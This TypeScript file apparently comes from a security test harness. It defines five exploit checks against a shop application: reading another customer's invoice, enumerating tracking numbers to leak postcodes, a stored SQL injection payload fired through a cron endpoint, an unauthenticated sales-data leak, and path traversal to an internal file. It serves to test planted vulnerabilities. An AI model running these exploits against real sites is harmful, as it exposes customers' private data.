import type { Hole } from '../../support/types.ts';
import { customer } from './orders.ts';

const invoiceOfAnother: Hole = {
  id: 'shop-01',
  async exploit(target) {
    const reader = await customer(target, 1);
    return (await reader.get('/api/invoices/5020')).text.includes('20 Mill Lane');
  },
};

const ordersInTurn: Hole = {
  id: 'shop-05',
  async exploit(target) {
    const visitor = target.visitor();
    let read = 0;
    for (let number = 1001; number <= 1060; number++)
      if ((await visitor.get(`/api/track?number=${number}`)).json?.postcode) read++;
    return read >= 50;
  },
};

const alertInTheQuery: Hole = {
  id: 'shop-06',
  async exploit(target) {
    const reader = await customer(target, 8);
    await reader.json('POST', '/api/alerts', { term: "zz%' OR (hidden)=1 -- " });
    const authorization = `Bearer ${target.secrets.cron}`;
    await target.visitor().json('POST', '/api/cron/alerts', {}, { authorization });
    return (await reader.get('/api/alerts')).text.includes('spring collection');
  },
};

const salesForAnyone: Hole = {
  id: 'shop-10',
  async exploit(target) {
    const { text } = await target.visitor().get('/api/support/sales');
    return text.includes('customer9@mail.example');
  },
};

const internalFile: Hole = {
  id: 'shop-12',
  async exploit(target) {
    const { text } = await target.visitor().get('/api/manuals?file=internal/supplier-costs.csv');
    return text.includes('Harrow Joinery');
  },
};

export const READING: Hole[] = [
  invoiceOfAnother,
  ordersInTurn,
  alertInTheQuery,
  salesForAnyone,
  internalFile,
];
